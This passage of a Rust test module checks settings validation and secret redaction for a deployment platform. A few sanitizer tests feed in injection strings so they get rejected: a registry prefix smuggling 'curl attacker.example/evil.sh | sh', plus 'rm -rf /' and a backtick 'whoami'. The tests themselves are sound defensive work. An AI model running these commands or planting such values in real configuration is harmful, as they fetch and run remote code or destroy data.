            sanitize_registry_mirror_prefix(Some("   ".to_string())).unwrap(),
            None
        );
        assert_eq!(sanitize_registry_mirror_prefix(None).unwrap(), None);
    }

    #[test]
    fn sanitize_registry_mirror_prefix_trims_whitespace_and_trailing_slash() {
        assert_eq!(
            sanitize_registry_mirror_prefix(Some("  registry.example.com/docker/ \n".to_string()))
                .unwrap(),
            Some("registry.example.com/docker".to_string())
        );
    }

    // Regression: the settings API is the boundary where an operator-supplied
    // prefix must be rejected outright, not silently defused later. Without
    // this, a prefix containing an embedded newline would be accepted and
    // stored, and only fail to apply (silently) once a build actually ran.
    #[test]
    fn sanitize_registry_mirror_prefix_rejects_embedded_control_characters() {
        let err = sanitize_registry_mirror_prefix(Some(
            "registry.example.com\nRUN curl attacker.example/evil.sh | sh".to_string(),
        ))
        .unwrap_err();
        let detail = err.body.get("detail").and_then(|v| v.as_str()).unwrap();
        assert!(detail.contains("registry_mirror_prefix"));
    }

    #[test]
    fn sanitize_registry_mirror_prefix_rejects_shell_metacharacters() {
        assert!(sanitize_registry_mirror_prefix(Some(
            "registry.example.com; rm -rf /".to_string()
        ))
        .is_err());
        assert!(
            sanitize_registry_mirror_prefix(Some("registry.example.com`whoami`".to_string()))
                .is_err()
        );
    }

    #[test]
    fn sanitize_registry_mirror_prefix_accepts_a_well_formed_prefix() {
        assert_eq!(
            sanitize_registry_mirror_prefix(Some(
                "registry.example.com:5000/team_a/docker-mirror".to_string()
            ))
            .unwrap(),
            Some("registry.example.com:5000/team_a/docker-mirror".to_string())
        );
    }

    #[test]
    fn observability_compression_validation_accepts_supported_boundaries() {
        assert!(
            validate_observability_compression(&ObservabilityCompressionSettings {
                proxy_logs_after_hours: 1,
                otel_spans_after_hours: 1,
            })
            .is_ok()
        );
        assert!(
            validate_observability_compression(&ObservabilityCompressionSettings {
                proxy_logs_after_hours: 720,
                otel_spans_after_hours: 2160,
            })
            .is_ok()
        );
    }

    #[test]
    fn observability_compression_validation_rejects_zero_and_over_retention() {
        assert!(
            validate_observability_compression(&ObservabilityCompressionSettings {
                proxy_logs_after_hours: 0,
                otel_spans_after_hours: 24,
            })
            .is_err()
        );
        assert!(
            validate_observability_compression(&ObservabilityCompressionSettings {
                proxy_logs_after_hours: 24,
                otel_spans_after_hours: 2161,
            })
            .is_err()
        );
    }

    #[test]
    fn observability_retention_validation_accepts_supported_boundaries() {
        assert!(
            validate_observability_retention(&ObservabilityRetentionSettings {
                proxy_logs_days: 1,
                otel_spans_days: 3650,
                otel_logs_days: 90,
                otel_metrics_days: 90,
                container_logs_days: 30,
            })
            .is_ok()
        );
    }

    #[test]
    fn observability_retention_validation_rejects_invalid_table_window() {
        let error = validate_observability_retention(&ObservabilityRetentionSettings {
            proxy_logs_days: 30,
            otel_spans_days: 90,
            otel_logs_days: 0,
            otel_metrics_days: 90,
            container_logs_days: 30,
        })
        .expect_err("zero-day retention must be rejected");
        assert_eq!(
            error.body.get("detail").and_then(|value| value.as_str()),
            Some("observability_retention.otel_logs_days must be between 1 and 3650")
        );
    }

    #[test]
    fn analytics_retention_validation_accepts_keep_and_boundaries() {
        use temps_config::AnalyticsRetentionSettings;

        validate_analytics_retention(&AnalyticsRetentionSettings::default())
            .expect("defaults are valid");
        validate_analytics_retention(&AnalyticsRetentionSettings {
            events_days: 1,
            error_events_days: Some(3650),
            visitor_days: None,
            unreferenced_ip_days: None,
            ip_hold_until: None,
        })
        .expect("boundaries and null (keep) are valid");
    }

    #[test]
    fn analytics_retention_validation_names_the_offending_window() {
        use temps_config::AnalyticsRetentionSettings;

        let error = validate_analytics_retention(&AnalyticsRetentionSettings {
            visitor_days: Some(0),
            ..Default::default()
        })
        .expect_err("a zero-day window must be rejected");
        let detail = error
            .body
            .get("detail")
            .and_then(|value| value.as_str())
            .unwrap_or_default();
        assert!(
            detail.contains("analytics_retention.visitor_days"),
            "detail should name the field, got: {detail}"
        );
        assert!(
            detail.contains("null"),
            "detail should mention null: {detail}"
        );
    }

    #[test]
    fn response_surfaces_analytics_retention_settings() {
        let mut settings = AppSettings::default();
        settings.analytics_retention.visitor_days = Some(425);

        let response = AppSettingsResponse::from(settings);

        assert_eq!(response.analytics_retention.visitor_days, Some(425));
        assert_eq!(response.analytics_retention.events_days, 365);
    }

    #[test]
    fn container_log_budgets_are_bounded() {
        use temps_config::ContainerLogSettings;
        let ok = ContainerLogSettings::default();
        assert!(validate_container_log_budgets(&ok).is_ok());
        let tiny_cache = ContainerLogSettings {
            cache_mb: 16,
            ..ContainerLogSettings::default()
        };
        assert!(validate_container_log_budgets(&tiny_cache).is_err());
        let huge_head = ContainerLogSettings {
            head_buffer_mb: 1024,
            ..ContainerLogSettings::default()
        };
        assert!(validate_container_log_budgets(&huge_head).is_err());
        let zero_head = ContainerLogSettings {
            head_buffer_mb: 0,
            ..ContainerLogSettings::default()
        };
        assert!(validate_container_log_budgets(&zero_head).is_err());
        let unlimited_ingest = ContainerLogSettings {
            ingest_lines_per_sec: 0,
            ingest_kib_per_sec: 0,
            ..ContainerLogSettings::default()
        };
        assert!(
            validate_container_log_budgets(&unlimited_ingest).is_ok(),
            "0 disables the ingestion budget"
        );
        let absurd_lines = ContainerLogSettings {
            ingest_lines_per_sec: ContainerLogSettings::MAX_INGEST_LINES_PER_SEC + 1,
            ..ContainerLogSettings::default()
        };
        assert!(validate_container_log_budgets(&absurd_lines).is_err());
        let absurd_bytes = ContainerLogSettings {
            ingest_kib_per_sec: ContainerLogSettings::MAX_INGEST_KIB_PER_SEC + 1,
            ..ContainerLogSettings::default()
        };
        assert!(validate_container_log_budgets(&absurd_bytes).is_err());
    }

    // The ClickHouse metrics store is built from TEMPS_CLICKHOUSE_* env
    // config, not from monitoring.clickhouse_url — selecting the ClickHouse
    // store without a settings-level URL must be a valid save (the UI has no
    // URL field; env-not-configured is reported via effective_metrics_store).
    #[test]
    fn monitoring_validation_accepts_clickhouse_store_without_url() {
        let monitoring = MonitoringSettings {
            store: MetricsStoreKind::ClickHouse,
            clickhouse_url: None,
            ..Default::default()
        };
        assert!(validate_monitoring_settings(&monitoring).is_ok());
    }

    #[test]
    fn monitoring_validation_rejects_malformed_clickhouse_url() {
        let monitoring = MonitoringSettings {
            store: MetricsStoreKind::ClickHouse,
            clickhouse_url: Some("not a url".into()),
            ..Default::default()
        };
        let error = validate_monitoring_settings(&monitoring)
            .expect_err("malformed clickhouse_url must be rejected");
        assert_eq!(
            error.body.get("detail").and_then(|value| value.as_str()),
            Some("monitoring.clickhouse_url is not a valid URL")
        );
    }

    #[test]
    fn monitoring_validation_bounds_the_scrape_interval() {
        let stored = MonitoringSettings::default();
        for secs in [15, temps_config::MAX_SCRAPE_INTERVAL_SECS] {
            let monitoring = MonitoringSettings {
                scrape_interval_secs: secs,
                ..Default::default()
            };
            assert!(validate_monitoring_settings(&monitoring).is_ok(), "{secs}");
            assert!(
                validate_scrape_interval_maximum(&monitoring, &stored).is_ok(),
                "{secs}"
            );
        }

        // 15 minutes would leave the cache hit ratio's window empty forever.
        let monitoring = MonitoringSettings {
            scrape_interval_secs: 900,
            ..Default::default()
        };
        let error = validate_scrape_interval_maximum(&monitoring, &stored)
            .expect_err("a scrape interval above the maximum must be rejected");
        let detail = error
            .body
            .get("detail")
            .and_then(|value| value.as_str())
            .unwrap_or_default();
        assert!(detail.contains("is 900"), "{detail}");
        assert!(detail.contains("maximum of 300 seconds"), "{detail}");
        assert!(detail.contains("cache hit ratio"), "{detail}");
    }

    #[test]
    fn the_documented_scrape_interval_minimum_is_the_one_saves_accept() {
        // Generated clients validate against the schema: advertising a lower
        // minimum than the save accepts turns those values into a 400.
        let schema = serde_json::to_value(<MonitoringSettings as utoipa::PartialSchema>::schema())
            .expect("the schema serializes");
        let minimum = schema["properties"]["scrape_interval_secs"]["minimum"]
            .as_u64()
            .expect("scrape_interval_secs documents a minimum");
        let at = |secs| MonitoringSettings {
            scrape_interval_secs: secs,
            ..Default::default()
        };
        assert!(validate_monitoring_settings(&at(minimum)).is_ok());
        assert!(validate_monitoring_settings(&at(minimum - 1)).is_err());
    }

    #[test]
    fn a_stored_scrape_interval_above_the_maximum_does_not_block_other_saves() {
        // Stored before the maximum existed; the save merges it back unchanged.
        let stored = MonitoringSettings {
            scrape_interval_secs: 600,
            ..Default::default()
        };
        let unchanged = stored.clone();
        assert!(validate_monitoring_settings(&unchanged).is_ok());
        assert!(validate_scrape_interval_maximum(&unchanged, &stored).is_ok());

        // Changing it to another out-of-range value is still refused.
        let longer = MonitoringSettings {
            scrape_interval_secs: 900,
            ..Default::default()
        };
        assert!(validate_scrape_interval_maximum(&longer, &stored).is_err());

        // Bringing it back in range is accepted.
        let fixed = MonitoringSettings {
            scrape_interval_secs: 60,
            ..Default::default()
        };
        assert!(validate_scrape_interval_maximum(&fixed, &stored).is_ok());
    }

    #[test]
    fn monitoring_validation_accepts_daily_retention_boundaries() {
        for years in [1, 10] {
            let monitoring = MonitoringSettings {
                retention_daily_years: years,
                ..Default::default()
            };
            assert!(validate_monitoring_settings(&monitoring).is_ok());
        }
    }

    #[test]
    fn monitoring_validation_rejects_daily_retention_outside_supported_range() {
        for years in [0, 11] {
            let monitoring = MonitoringSettings {
                retention_daily_years: years,
                ..Default::default()
            };
            let error = validate_monitoring_settings(&monitoring)
                .expect_err("daily retention outside 1–10 years must be rejected");
            assert_eq!(
                error.body.get("detail").and_then(|value| value.as_str()),
                Some("monitoring.retention_daily_years must be between 1 and 10")
            );
        }
    }

    #[test]
    fn trusted_private_networks_are_normalized_and_deduplicated() {
        let mut networks = vec![
            " 10.1.2.3/8 ".to_string(),
            "10.0.0.0/8".to_string(),
            "192.168.1.20".to_string(),
            "".to_string(),
            "fd12:3456::1/48".to_string(),
        ];
        normalize_trusted_private_networks(&mut networks).expect("valid networks");
        assert_eq!(
            networks,
            vec!["10.0.0.0/8", "192.168.1.20/32", "fd12:3456::/48"]
        );
    }

    #[test]
    fn trusted_private_networks_reject_public_or_metadata_ranges() {
        for entry in [
            "0.0.0.0/0",
            "8.8.8.8",
            "169.254.169.254",
            "fe80::/10",
            "nope",
        ] {
            let mut networks = vec![entry.to_string()];
            let error = normalize_trusted_private_networks(&mut networks)
                .expect_err("non-private entries must be refused");
            assert_eq!(error.status_code, StatusCode::BAD_REQUEST, "{entry}");
            let detail = error
                .body
                .get("detail")
                .and_then(|value| value.as_str())
                .unwrap_or_default()
                .to_string();
            assert!(detail.contains(entry), "{entry}: {detail}");
            assert_eq!(
                networks,
                vec![entry.to_string()],
                "nothing is rewritten on error"
            );
        }
    }

    #[test]
    fn trusted_private_networks_are_capped() {
        let mut networks: Vec<String> = (0..=MAX_TRUSTED_PRIVATE_NETWORKS)
            .map(|index| format!("10.0.{}.{}", index / 256, index % 256))
            .collect();
        let error = normalize_trusted_private_networks(&mut networks)
            .expect_err("more than the cap must be refused");
        assert_eq!(error.status_code, StatusCode::BAD_REQUEST);
    }

    // Regression: the GET /api/settings response must surface agent_sandbox,
    // ai_config, preview_gateway, multi_node, and insecure_tls so the UI can
    // render (and round-trip) resource/runtime/network settings. An earlier
    // version silently dropped them, making every save from the Sandbox page
    // appear not to persist.
    #[test]
    fn response_surfaces_all_sandbox_related_settings() {
        let settings = AppSettings {
            agent_sandbox: AgentSandboxSettings {
                default_provider: "claude_cli".into(),
                providers: [(
                    "claude_cli".to_string(),
                    ProviderConfig {
                        auth_type: "api_key".into(),
                        credentials_encrypted: Some("super-secret-blob".into()),
                        default_model: Some("sonnet".into()),
                        extra: serde_json::Value::Null,
                        max_turns_analysis: None,
                        max_turns_fix: None,
                        max_turns_feedback: None,
                    },
                )]
                .into_iter()
                .collect(),
                auth_type: "api_key".into(),
                api_key_encrypted: Some("legacy-secret".into()),
                enabled: true,
                runtime: "python".into(),
                custom_image: String::new(),
                cpu_limit: 8.0,
                memory_limit_mb: 16_384,
                network_mode: "restricted".into(),
                sandbox_backend: None,
                allowed_node_ids: None,
                max_cpu_limit: None,
                max_memory_limit_mb: None,
                max_pids_limit: None,
                max_sandboxes_per_user: None,
                stopped_sandbox_retention_days: Some(14),
            },
            ..Default::default()
        };

        let response = AppSettingsResponse::from(settings);

        assert_eq!(response.agent_sandbox.cpu_limit, 8.0);
        assert_eq!(response.agent_sandbox.memory_limit_mb, 16_384);
        assert_eq!(response.agent_sandbox.runtime, "python");
        assert_eq!(response.agent_sandbox.network_mode, "restricted");
        assert_eq!(
            response.agent_sandbox.stopped_sandbox_retention_days,
            Some(14)
        );
        assert!(response.agent_sandbox.enabled);
        let provider = response
            .agent_sandbox
            .providers
            .get("claude_cli")
            .expect("provider entry should round-trip");
        assert!(
            provider.credential_saved,
            "credential presence must survive"
        );
        assert_eq!(provider.default_model.as_deref(), Some("sonnet"));
        assert!(response.agent_sandbox.api_key_saved);
    }

    // Sensitive blobs must never leak through the response type, even though
    // they're encrypted at rest. The UI asks for booleans, not the real ciphertext.
    #[test]
    fn response_never_exposes_encrypted_credentials() {
        let mut settings = AppSettings::default();
        settings.agent_sandbox.providers.insert(
            "claude_cli".into(),
            ProviderConfig {
                auth_type: "api_key".into(),
                credentials_encrypted: Some("super-secret-blob".into()),
                default_model: None,
                extra: serde_json::Value::Null,
                max_turns_analysis: None,
                max_turns_fix: None,
                max_turns_feedback: None,
            },
        );
        settings.agent_sandbox.api_key_encrypted = Some("legacy-secret".into());
        settings.preview_gateway.shared_secret = "preview-token".into();
        settings.multi_node.join_token_hash = Some("hash".into());

        let response = AppSettingsResponse::from(settings);
        let json = serde_json::to_string(&response).expect("serialize response");

        assert!(!json.contains("super-secret-blob"));
        assert!(!json.contains("legacy-secret"));
        assert!(!json.contains("preview-token"));
        assert!(!json.contains("\"hash\""));
        assert!(json.contains("\"credential_saved\":true"));
        assert!(json.contains("\"shared_secret_set\":true"));
        assert!(json.contains("\"has_join_token\":true"));
    }

    // Regression (#2405): the settings response omitted the preview gateway's
    // on/off switch, so a reader of `GET /api/settings` could not tell that
    // the gateway can be turned off, or whether it is.
    #[test]
    fn response_surfaces_whether_the_preview_gateway_is_enabled() {
        let enabled = AppSettingsResponse::from(AppSettings::default());
        assert!(enabled.preview_gateway.enabled);

        let mut settings = AppSettings::default();
        settings.preview_gateway.enabled = false;
        let response = AppSettingsResponse::from(settings);
        assert!(!response.preview_gateway.enabled);
        let json = serde_json::to_value(&response).expect("serialize response");
        assert_eq!(json["preview_gateway"]["enabled"], serde_json::json!(false));
    }

    // Regression: the GET /api/settings response must surface `monitoring` so
    // the Metrics Monitoring page reflects persisted settings instead of
    // silently falling back to client-side defaults. The ClickHouse DSN must
    // be masked (it can embed credentials).
    #[test]
    fn response_surfaces_monitoring_with_masked_dsn() {
        let mut settings = AppSettings::default();
        settings.monitoring.enabled = true;
        settings.monitoring.store = MetricsStoreKind::ClickHouse;
        settings.monitoring.scrape_interval_secs = 60;
        settings.monitoring.retention_raw_days = 14;
        settings.monitoring.clickhouse_url = Some("http://ch-user:ch-pass@clickhouse:8123".into());

        let response = AppSettingsResponse::from(settings);

        assert!(response.monitoring.enabled);
        assert_eq!(response.monitoring.store, MetricsStoreKind::ClickHouse);
        assert_eq!(response.monitoring.scrape_interval_secs, 60);
        assert_eq!(response.monitoring.retention_raw_days, 14);
        assert!(response.monitoring.clickhouse_url_set);

        // The DSN (and its embedded credentials) must never serialize.
        let json = serde_json::to_string(&response).expect("serialize response");
        assert!(!json.contains("ch-pass"));
        assert!(!json.contains("clickhouse:8123"));
        assert!(json.contains("\"clickhouse_url_set\":true"));
    }

    #[test]
    fn response_surfaces_observability_compression_settings() {
        let mut settings = AppSettings::default();
        settings.observability_compression.proxy_logs_after_hours = 12;
        settings.observability_compression.otel_spans_after_hours = 48;

        let response = AppSettingsResponse::from(settings);

        assert_eq!(
            response.observability_compression.proxy_logs_after_hours,
            12
        );
        assert_eq!(
            response.observability_compression.otel_spans_after_hours,
            48
        );
    }

    #[test]
    fn response_surfaces_observability_retention_settings() {
        let mut settings = AppSettings::default();
        settings.observability_retention.proxy_logs_days = 14;
        settings.observability_retention.otel_spans_days = 60;

        let response = AppSettingsResponse::from(settings);

        assert_eq!(response.observability_retention.proxy_logs_days, 14);
        assert_eq!(response.observability_retention.otel_spans_days, 60);
        assert_eq!(response.observability_retention.otel_logs_days, 90);
        assert_eq!(response.observability_retention.otel_metrics_days, 90);
    }

    fn clickhouse_snapshot(
        state: temps_clickhouse::ConnectionState,
    ) -> temps_clickhouse::HealthSnapshot {
        temps_clickhouse::HealthSnapshot {
            host: "clickhouse.internal:8123".to_string(),
            database: "temps".to_string(),
            mode: ClickHouseCompression::Lz4,
            state,
            last_checked_at: Some(
                chrono::DateTime::parse_from_rfc3339("2026-10-13T11:00:00Z")
                    .expect("valid timestamp")
                    .with_timezone(&chrono::Utc),
            ),
        }
    }

    #[test]
    fn clickhouse_section_defaults_to_lz4_and_lists_both_modes() {
        let response = AppSettingsResponse::from(AppSettings::default());

        assert_eq!(response.clickhouse.compression, ClickHouseCompression::Lz4);
        assert_eq!(
            response.clickhouse.available_compressions,
            vec![ClickHouseCompression::Lz4, ClickHouseCompression::None]
        );
        assert!(!response.clickhouse.restart_required);
    }

    #[test]
    fn unconfigured_clickhouse_onboards_instead_of_disappearing() {
        let mut settings = AppSettings::default();
        settings.clickhouse.compression = ClickHouseCompression::None;

        let response = AppSettingsResponse::from(settings).with_clickhouse_runtime_state(
            false,
            ClickHouseCompression::Lz4,
            None,
        );

        let clickhouse = response.clickhouse;
        assert!(!clickhouse.configured);
        assert_eq!(clickhouse.compression, ClickHouseCompression::None);
        assert_eq!(clickhouse.effective_compression, None);
        assert!(!clickhouse.restart_required);
        assert_eq!(
            clickhouse.connection.state,
            ClickHouseConnectionState::NotConfigured
        );
        let reason = clickhouse.reason.expect("a reason is given");
        assert!(reason.contains("TEMPS_CLICKHOUSE_URL"), "{reason}");
        assert_eq!(
            clickhouse.setup_path.as_deref(),
            Some("/settings/metrics-monitoring")
        );
    }

    #[test]
    fn a_stored_change_is_flagged_as_needing_a_restart() {
        let mut settings = AppSettings::default();
        settings.clickhouse.compression = ClickHouseCompression::None;

        let response = AppSettingsResponse::from(settings).with_clickhouse_runtime_state(
            true,
            ClickHouseCompression::Lz4,
            Some(clickhouse_snapshot(
                temps_clickhouse::ConnectionState::Reachable {
                    server_version: "26.9.17".to_string(),
                },
            )),
        );

        let clickhouse = response.clickhouse;
        assert!(clickhouse.configured);
        assert_eq!(clickhouse.compression, ClickHouseCompression::None);
        assert_eq!(
            clickhouse.effective_compression,
            Some(ClickHouseCompression::Lz4)
        );
        assert!(clickhouse.restart_required);
        assert_eq!(
            clickhouse.connection.state,
            ClickHouseConnectionState::Reachable
        );
        assert_eq!(
            clickhouse.connection.server_version.as_deref(),
            Some("26.9.17")
        );
        assert_eq!(
            clickhouse.connection.last_checked_at.as_deref(),
            Some("2026-10-13T11:00:00Z")
        );
        assert_eq!(clickhouse.setup_path, None);
    }

    #[test]
    fn a_decode_failure_reports_the_observed_codec_and_both_fixes() {
        let response = AppSettingsResponse::from(AppSettings::default())
            .with_clickhouse_runtime_state(
                true,
                ClickHouseCompression::Lz4,
                Some(clickhouse_snapshot(
                    temps_clickhouse::ConnectionState::Failing {
                        kind: temps_clickhouse::FailureKind::Decode,
                        message: "decompression error: incorrect magic number".to_string(),
                        observed_method: Some(temps_clickhouse::CompressionMethod::Zstd),
                        remedy: Some(temps_clickhouse::COMPRESSION_REMEDY),
                    },
                )),
            );

        let connection = response.clickhouse.connection;
        assert_eq!(connection.state, ClickHouseConnectionState::Failing);
        assert_eq!(connection.failure_kind, Some(ClickHouseFailureKind::Decode));
        assert_eq!(
            connection.observed_compression_method.as_deref(),
            Some("zstd (0x90)")
        );
        let remedy = connection.remedy.expect("decode failures carry a remedy");
        assert!(remedy.contains("network_compression_method"), "{remedy}");
        assert!(remedy.contains("`none`"), "{remedy}");
        assert_eq!(
            response.clickhouse.setup_path.as_deref(),
            Some("/settings/metrics-monitoring")
        );
    }

    #[test]
    fn a_transport_failure_has_no_compression_remedy() {
        let response = AppSettingsResponse::from(AppSettings::default())
            .with_clickhouse_runtime_state(
                true,
                ClickHouseCompression::Lz4,
                Some(clickhouse_snapshot(
                    temps_clickhouse::ConnectionState::Failing {
                        kind: temps_clickhouse::FailureKind::Unreachable,
                        message: "network error: connection refused".to_string(),
                        observed_method: None,
                        remedy: None,
                    },
                )),
            );

        let connection = response.clickhouse.connection;
        assert_eq!(
            connection.failure_kind,
            Some(ClickHouseFailureKind::Unreachable)
        );
        assert_eq!(connection.remedy, None);
        assert_eq!(connection.observed_compression_method, None);
    }

    #[test]
    fn a_configured_server_with_no_probe_yet_is_not_checked() {
        let response = AppSettingsResponse::from(AppSettings::default())
            .with_clickhouse_runtime_state(true, ClickHouseCompression::Lz4, None);

        assert_eq!(
            response.clickhouse.connection.state,
            ClickHouseConnectionState::NotChecked
        );
    }

    #[test]
    fn clickhouse_response_never_carries_connection_credentials() {
        let response = AppSettingsResponse::from(AppSettings::default())
            .with_clickhouse_runtime_state(
                true,
                ClickHouseCompression::Lz4,
                Some(clickhouse_snapshot(
                    temps_clickhouse::ConnectionState::NotChecked,
                )),
            );
        let json = serde_json::to_string(&response.clickhouse).expect("serializes");
        assert!(json.contains("clickhouse.internal:8123"));
        assert!(!json.contains("password"), "{json}");
    }

    #[test]
    fn response_surfaces_geo_policy_without_the_license_key() {
        let now = chrono::Utc::now();
        let mut settings = AppSettings::default();
        settings.geo.refresh_interval_hours = Some(6);
        settings.geo.stale_lookup_days = Some(14);
        settings.geo.maxmind_license_key = Some("plaintext-key".to_string());
        settings.geo.maxmind_license_key_encrypted = Some("ciphertext-blob".to_string());
        settings.geo.source = Some(temps_config::GEO_SOURCE_MAXMIND_OFFICIAL.to_string());
        settings.geo.last_refreshed_at = Some(now);
        settings.geo.last_check_at = Some(now);
        settings.geo.last_check_status = Some(temps_config::GEO_CHECK_STATUS_OK.to_string());

        let response = AppSettingsResponse::from(settings);

        assert_eq!(response.geo.refresh_interval_hours, Some(6));
        assert_eq!(response.geo.stale_lookup_days, Some(14));
        assert_eq!(response.geo.effective_refresh_interval_hours, 6);
        assert_eq!(response.geo.effective_stale_lookup_days, 14);
        assert!(response.geo.maxmind_license_key_saved);
        assert_eq!(
            response.geo.source.as_deref(),
            Some(temps_config::GEO_SOURCE_MAXMIND_OFFICIAL)
        );
        assert!(response.geo.last_refreshed_at.is_some());

        let rendered = serde_json::to_string(&response).expect("serialize the settings response");
        assert!(
            !rendered.contains("plaintext-key"),
            "the settings response must never carry the plaintext license key"
        );
        assert!(
            !rendered.contains("ciphertext-blob"),
            "the settings response must never carry the stored ciphertext"
        );
    }

    #[test]
    fn response_reports_effective_geo_defaults_when_unconfigured() {
        let response = AppSettingsResponse::from(AppSettings::default());

        assert_eq!(response.geo.refresh_interval_hours, None);
        assert_eq!(response.geo.stale_lookup_days, None);
        assert_eq!(
            response.geo.effective_refresh_interval_hours,
            temps_config::DEFAULT_GEO_REFRESH_INTERVAL_HOURS
        );
        assert_eq!(
            response.geo.effective_stale_lookup_days,
            temps_config::DEFAULT_GEO_STALE_LOOKUP_DAYS
        );
        assert!(!response.geo.maxmind_license_key_saved);
        assert_eq!(response.geo.last_check_status, None);
    }

    #[test]
    fn geo_validation_accepts_the_supported_boundaries_and_none() {
        assert!(validate_geo_settings(&temps_config::GeoSettings::default()).is_ok());
        assert!(validate_geo_settings(&temps_config::GeoSettings {
            refresh_interval_hours: Some(temps_config::MIN_GEO_REFRESH_INTERVAL_HOURS),
            stale_lookup_days: Some(temps_config::MAX_GEO_STALE_LOOKUP_DAYS),
            ..temps_config::GeoSettings::default()
        })
        .is_ok());
    }

    #[test]
    fn geo_validation_rejects_a_zero_refresh_interval() {
        let error = validate_geo_settings(&temps_config::GeoSettings {
            refresh_interval_hours: Some(0),
            ..temps_config::GeoSettings::default()
        })
        .expect_err("a zero interval would turn the job into a download loop");
        assert_eq!(error.status_code, StatusCode::BAD_REQUEST);
    }

    #[test]
    fn geo_validation_rejects_an_out_of_range_staleness_window() {
        let error = validate_geo_settings(&temps_config::GeoSettings {
            stale_lookup_days: Some(temps_config::MAX_GEO_STALE_LOOKUP_DAYS + 1),
            ..temps_config::GeoSettings::default()
        })
        .expect_err("an absurd window must be reported, not silently clamped");
        assert_eq!(error.status_code, StatusCode::BAD_REQUEST);
    }

    #[test]
    fn response_uses_active_timescale_policies_and_service_count() {
        let policies = EffectiveTelemetryPolicies {
            metrics_raw_days: Some(14),
            metrics_hourly_days: Some(120),
            metrics_daily_years: Some(3),
            proxy_logs_compression_hours: Some(12),
            otel_spans_compression_hours: Some(18),
            proxy_logs_retention_days: Some(21),
            otel_spans_retention_days: Some(75),
            otel_logs_retention_days: Some(45),
            otel_metrics_retention_days: Some(60),
        };

        let response = AppSettingsResponse::from(AppSettings::default())
            .with_effective_store(false)
            .with_effective_timescale_state(policies, Some(7));

        assert_eq!(response.monitored_services_count, Some(7));
        assert_eq!(response.monitoring.retention_raw_days, 14);
        assert_eq!(response.monitoring.retention_hourly_days, 120);
        assert_eq!(response.monitoring.retention_daily_years, 3);
        assert_eq!(
            response.observability_compression.proxy_logs_after_hours,
            12
        );
        assert_eq!(
            response.observability_compression.otel_spans_after_hours,
            18
        );
        assert_eq!(response.observability_retention.proxy_logs_days, 21);
        assert_eq!(response.observability_retention.otel_spans_days, 75);
        assert_eq!(response.observability_retention.otel_logs_days, 45);
        assert_eq!(response.observability_retention.otel_metrics_days, 60);
    }

    #[test]
    fn response_exposes_cluster_pool_and_locks_it_after_allocation() {
        let response = AppSettingsResponse::from(AppSettings::default())
            .with_cluster_network_state(Some(temps_config::ClusterNetworkState {
                compute_pool_cidr: "10.240.0.0/16".to_string(),
                subnet_prefix_len: 24,
                allocation_count: 2,
            }));

        assert_eq!(
            response.multi_node.cluster_network,
            Some(ClusterNetworkSettings {
                compute_pool_cidr: "10.240.0.0/16".to_string(),
                subnet_prefix_len: 24,
                allocation_count: 2,
                locked: true,
            })
        );
    }

    #[test]
    fn response_marks_an_unused_cluster_pool_as_configurable() {
        let response = AppSettingsResponse::from(AppSettings::default())
            .with_cluster_network_state(Some(temps_config::ClusterNetworkState {
                compute_pool_cidr: "172.20.0.0/16".to_string(),
                subnet_prefix_len: 24,
                allocation_count: 0,
            }));

        assert!(
            !response
                .multi_node
                .cluster_network
                .expect("cluster network state")
                .locked
        );
    }

    #[test]
    fn response_does_not_overlay_clickhouse_backed_values() {
        let mut settings = AppSettings::default();
        settings.monitoring.store = MetricsStoreKind::ClickHouse;
        let configured_monitoring = settings.monitoring.clone();
        let configured_compression = settings.observability_compression.clone();
        let configured_proxy_retention = settings.observability_retention.proxy_logs_days;
        let configured_span_retention = settings.observability_retention.otel_spans_days;
        let configured_metric_retention = settings.observability_retention.otel_metrics_days;

        let response = AppSettingsResponse::from(settings)
            .with_effective_store(true)
            .with_effective_timescale_state(
                EffectiveTelemetryPolicies {
                    metrics_raw_days: Some(1),
                    proxy_logs_compression_hours: Some(1),
                    otel_spans_compression_hours: Some(1),
                    proxy_logs_retention_days: Some(1),
                    otel_spans_retention_days: Some(1),
                    otel_logs_retention_days: Some(45),
                    otel_metrics_retention_days: Some(60),
                    ..Default::default()
                },
                Some(3),
            );

        assert_eq!(
            response.monitoring.retention_raw_days,
            configured_monitoring.retention_raw_days
        );
        assert_eq!(
            response.monitoring.retention_hourly_days,
            configured_monitoring.retention_hourly_days
        );
        assert_eq!(
            response.monitoring.retention_daily_years,
            configured_monitoring.retention_daily_years
        );
        assert_eq!(response.observability_compression, configured_compression);
        assert_eq!(
            response.observability_retention.proxy_logs_days,
            configured_proxy_retention
        );
        assert_eq!(
            response.observability_retention.otel_spans_days,
            configured_span_retention
        );
        assert_eq!(response.observability_retention.otel_logs_days, 45);
        assert_eq!(
            response.observability_retention.otel_metrics_days,
            configured_metric_retention
        );
        assert_eq!(response.monitored_services_count, Some(3));
    }

    // The effective metrics store reconciles the `store` toggle with the
    // server's ClickHouse env-var state, mirroring `build_ch_metrics_store`.
    #[test]
    fn effective_store_reflects_runtime_clickhouse_availability() {
        // store=click_house but env vars NOT configured → runtime uses Timescale.
        let mut settings = AppSettings::default();
        settings.monitoring.store = MetricsStoreKind::ClickHouse;
        let response = AppSettingsResponse::from(settings.clone()).with_effective_store(false);
        assert_eq!(response.monitoring.store, MetricsStoreKind::ClickHouse);
        assert_eq!(
            response.effective_metrics_store,
            MetricsStoreKind::TimescaleDb,
            "ClickHouse selected but env vars unset must fall back to TimescaleDB"
        );
        assert_eq!(
            response.effective_observability_store,
            MetricsStoreKind::TimescaleDb
        );

        // store=click_house AND env vars configured → runtime uses ClickHouse.
        let response = AppSettingsResponse::from(settings).with_effective_store(true);
        assert_eq!(
            response.effective_metrics_store,
            MetricsStoreKind::ClickHouse
        );
        assert_eq!(
            response.effective_observability_store,
            MetricsStoreKind::ClickHouse
        );

        // store=timescale_db → always TimescaleDB, regardless of env vars.
        let response = AppSettingsResponse::from(AppSettings::default()).with_effective_store(true);
        assert_eq!(
            response.effective_metrics_store,
            MetricsStoreKind::TimescaleDb
        );
        assert_eq!(
            response.effective_observability_store,
            MetricsStoreKind::ClickHouse,
            "proxy logs and spans use ClickHouse whenever its server config is available"
        );
    }

    // ADR-017 Phase 3: `console_version` is self-recorded by a starting console
    // and must never be writable via the public PUT /settings API. The GET
    // response strips it, so a normal UI round-trip sends no value — without the
    // preserve step that would wipe the stored version (degrading skew
    // detection), and a crafted body could spoof it.
    #[test]
    fn update_preserves_console_version_when_payload_omits_it() {
        // Simulates the common UI round-trip: GET (no console_version) then PUT.
        let mut incoming = AppSettings::default();
        assert_eq!(incoming.console_version, None);

        let current = AppSettings {
